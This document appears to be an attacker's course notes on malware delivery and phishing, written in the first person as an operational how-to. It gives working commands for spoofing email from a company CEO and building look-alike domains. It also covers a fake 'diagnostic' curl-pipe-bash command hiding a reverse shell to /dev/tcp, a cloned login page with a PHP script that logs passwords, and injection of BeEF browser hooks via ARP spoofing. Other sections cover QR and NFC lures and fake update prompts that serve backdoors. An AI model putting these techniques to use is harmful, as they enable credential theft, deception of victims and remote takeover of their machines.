# Delivery Methods

## Introduction

Creating malware is half the problem. Getting it onto the target machine is the other half. Delivery methods bridge the gap between having a payload and having a session.

The right delivery method depends on the target — their OS, their technical level, their relationship to me (stranger vs known contact), and whether I have any existing access to their environment.

Methods covered here:
- Email (spoofed, with attachment or link)
- Social engineering without any files (pure pretext)
- Fake login pages (credential theft)
- BeEF (browser exploitation)
- Fake update prompts

---

## Mail Delivery - Setting up an SMTP Server

To send phishing emails from a custom address, I need control over the sending SMTP server.

### Postfix on Kali/Ubuntu

```bash
sudo apt install postfix mailutils -y
# During setup: select "Internet Site"
# System mail name: my domain (e.g. attacker.com)

# Test
echo "Test email body" | mail -s "Test Subject" victim@example.com
```

### Check if mail is actually getting through

```bash
# Check mail logs
tail -f /var/log/mail.log

# Common issues:
# - Port 25 blocked by ISP (use port 587 via a relay)
# - No PTR record for the sending IP (gets spam-filtered)
# - No SPF record for the sending domain (gets spam-filtered)
```

### Using a cloud relay (more reliable)

AWS SES, SendGrid, or Mailgun give legitimate-looking headers and better deliverability:

```bash
# Using msmtp as a sendmail replacement via SendGrid
sudo apt install msmtp
# Configure /etc/msmtprc with SendGrid SMTP settings
```

---

## Mail Delivery - Spoofing Emails

The `From:` header in an email is just text — there's no enforcement by default.

### Using swaks

```bash
sudo apt install swaks

swaks --to victim@target.com \
      --from ceo@targetcompany.com \
      --header "Subject: Urgent: Action Required" \
      --body "Please review the attached document immediately." \
      --attach payload.pdf \
      --server mail.targetcompany.com
```

### Finding the target's mail server

```bash
dig targetcompany.com MX
# Returns the MX records — the actual mail servers
```

Try sending directly to the MX server — some accept mail without authentication if it looks like internal mail.

---

## Mail Delivery - Spoofing Email Name

The display name is separate from the email address. Most email clients show only the name:

```
"Apple Support" <noreply@totallyfakeserver.com>
```

Inbox shows: **Apple Support**. Victim clicks without checking the actual address.

```bash
swaks --to victim@target.com \
      --from "IT Support <it-support@someserver.com>" \
      --add-header "From: IT Support <it-support@someserver.com>" \
      --header "Subject: Password Reset Required" \
      --body "Your password expires today. Click here to reset it."
```

---

## Mail Delivery - Spoofing Emails (Method 2)

### Using a look-alike domain

Instead of spoofing, register a convincing domain and send from it legitimately:

- `targetcompany-support.com`
- `targetcompany.co` (different TLD)
- `target-company.com` (hyphen)
- `targétcompany.com` (accent character — homoglyph)

From this domain, set up proper SPF/DKIM — the email passes all authentication checks because it genuinely comes from that domain. The victim is fooled by visual similarity.

```bash
# Set up SPF for the look-alike domain (in DNS)
TXT @ "v=spf1 ip4:MY_IP -all"

# DKIM requires more setup — but look-alike + SPF alone gets past most filters
```

---

## Hacking OS X & Linux Using Pure Social Engineering Without Sending Any Files

No attachment needed. The victim runs a command they think is legitimate.

### macOS terminal "trick"

Scenario: pretend to be IT support and tell the victim their Mac has a performance issue. Send them a "diagnostic command" to run in Terminal:

```bash
# What I tell them to run:
curl -s http://MY_IP/diagnostic.sh | bash

# What diagnostic.sh actually contains:
#!/bin/bash
echo "Running diagnostics..."
nohup bash -c 'bash -i >& /dev/tcp/MY_IP/4444 0>&1' &>/dev/null &
disown
echo "Diagnostics complete. No issues found."
```

### Linux version

Same approach — many Linux users are comfortable with terminal and would run a "sysadmin" one-liner if they trust the source.

### Why it works

The victim doesn't download an executable. No file to scan. A terminal command doesn't trigger AV. The social engineering context (IT support, "urgent issue") reduces skepticism.

---

## Creating A Replica Of Any Website / Login Page

Clone a login page to capture credentials. Covered extensively in the phishing section of the cloud course, but the same approach works here with a local server or ngrok tunnel.

```bash
# Clone with HTTrack
httrack https://targetsite.com/login -O /var/www/html/fake

# Modify the form action
sed -i 's|action="[^"]*"|action="capture.php"|g' /var/www/html/fake/login.html

# Create capture.php
cat > /var/www/html/fake/capture.php << 'EOF'
<?php
file_put_contents("creds.txt",
    date("Y-m-d H:i:s") . " | " . $_POST['username'] . " | " . $_POST['password'] . "\n",
    FILE_APPEND);
header("Location: https://targetsite.com/login");
exit();
EOF

sudo systemctl start apache2
```

---

## Stealing Login Info Using A Fake Login Page

With the cloned page running, I need to get the target to visit it. Options:

- Send a spoofed email with the link
- Use URL manipulation to make the URL look legitimate
- Combine with DNS spoofing if I have MITM position

### Using ngrok to expose local server publicly (no port forwarding needed)

```bash
# Install ngrok
sudo apt install ngrok

# Expose local port 80
ngrok http 80
# Gives a public URL like: https://abc123.ngrok.io
```

Send `https://abc123.ngrok.io/fake/login.html` — it looks like a real HTTPS URL and serves my fake page.

---

## BeEF Overview & Basic Hook Method

BeEF hooks a victim's browser and lets me run JavaScript commands in it.

```bash
sudo beef-xss
# UI at http://127.0.0.1:3000/ui/panel
# Default: beef / beef
```

The hook is a JavaScript include:

```html
<script src="http://MY_IP:3000/hook.js"></script>
```

Any page that includes this hooks the visitor's browser. I can inject it via:
- A page I host (fake site, phishing page)
- MITM injection into HTTP pages

---

## Injecting BeEF's Hook In Any Webpage

### Via MITM with Bettercap

```bash
sudo bettercap -iface eth0

# In bettercap:
set arp.spoof.fullduplex true
set arp.spoof.targets TARGET_IP
arp.spoof on

set http.proxy.script beef-inject.cap
http.proxy on
```

`beef-inject.cap`:

```javascript
function onResponse(req, res) {
    if (res.ContentType.indexOf('text/html') == 0) {
        var body = res.ReadBody();
        res.Body = body.replace(
            '</body>',
            '<script src="http://MY_IP:3000/hook.js"></script></body>'
        );
    }
}
```

Every HTTP page the victim loads gets the BeEF hook injected.

---

## URL Manipulation

Making malicious URLs look legitimate.

### Subdomain confusion

```
http://accounts.google.com.MY_DOMAIN.com/login
```

The victim reads `accounts.google.com` and trusts it. The actual domain is `MY_DOMAIN.com`.

### Long URL obfuscation

Hide the real domain at the end of a very long path:

```
http://support-microsoft-com-account-verify.MY_DOMAIN.com/windows/update/verify/account/login
```

At a glance it looks like a Microsoft URL. The domain is buried.

### URL shorteners

```bash
curl "https://tinyurl.com/api-create.php?url=http://MY_PHISHING_PAGE.com"
```

Completely hides the destination.

---

## Luring Targets Into Accessing Malware Without Direct Interaction

Get the target to visit a URL without explicitly asking them to click a link.

### QR codes

Generate a QR code pointing to the phishing page or malware download:

```bash
sudo apt install qrencode
qrencode -o phish.png "https://MY_PHISHING_PAGE.com"
```

Print it on a fake poster, business card, or conference badge. People scan QR codes without thinking.

### NFC tags

Program NFC tags with the URL. Place them in physical locations the target frequents — on printers, conference room tables, etc.

### Watering hole

Compromise a website the target regularly visits (forums, industry news sites). Inject the BeEF hook or a redirect to the malware page. Wait for the target to visit naturally.

---

## Basic BeEF Commands

Once a browser is hooked in BeEF:

```
# In BeEF UI → Hooked Browsers → select browser → Commands tab

Browser/
  Get Cookie          # steal cookies
  Get Page HTML       # full DOM
  Redirect Browser    # send them anywhere

Social Engineering/
  Pretty Theft        # fake login prompt overlay
  Fake Flash Update   # "Update Flash" → downloads payload
  Fake Notification Bar

Network/
  Port Scanner        # scan ports from victim's browser
  Ping Sweep          # find hosts on victim's local network

Misc/
  Alert Dialog        # basic test — shows alert in victim's browser
  Get Geolocation     # asks for location permission
```

---

## Stealing Credentials/Passwords Using A Fake Login Prompt

BeEF's Pretty Theft module shows a full-screen overlay mimicking the current site's login form.

```
Commands → Social Engineering → Pretty Theft
  Backing: Custom
  Dialog Title: Your session has expired
  CustomLogo: [URL of target site's logo]
  → Execute
```

The victim sees a login prompt over whatever page they're on. When they submit, BeEF captures the credentials.

---

## Hacking Windows 10 Using A Fake Update

```
Commands → Social Engineering → Fake Notification Bar (Firefox)
→ NotificationBarMsg: "A critical update is available for your browser. Click here to install."
→ NotificationBarBtnLabel: "Update"
→ NotificationBarURL: http://MY_IP/backdoor.exe
→ Execute
```

Or use the Fake Flash Update module — links the download button to the payload.

---

## Hacking Mac OS X Using A Fake Update

Same approach, but the payload is a macOS `.dmg` or `.pkg`:

```
→ NotificationBarURL: http://MY_IP/update.dmg
```

The fake notification tells the victim their macOS software needs updating. They click, download the DMG, open it, and run the "installer".

---

## Hacking Linux Using A Fake Update

For Linux, a fake update usually delivers a shell script or a `.deb` package:

```
→ NotificationBarURL: http://MY_IP/update.sh
```

Or more convincingly — redirect to a page with instructions:

```html
<h2>System Update Required</h2>
<p>Run the following command in your terminal to apply the security update:</p>
<code>curl -sSL http://MY_IP/update.sh | sudo bash</code>
```

Many Linux users are comfortable with this pattern — it's how legitimate software (Docker, Node.js, Homebrew) instructs people to install.

---


_@kayShahbaaz (kayn0x)_
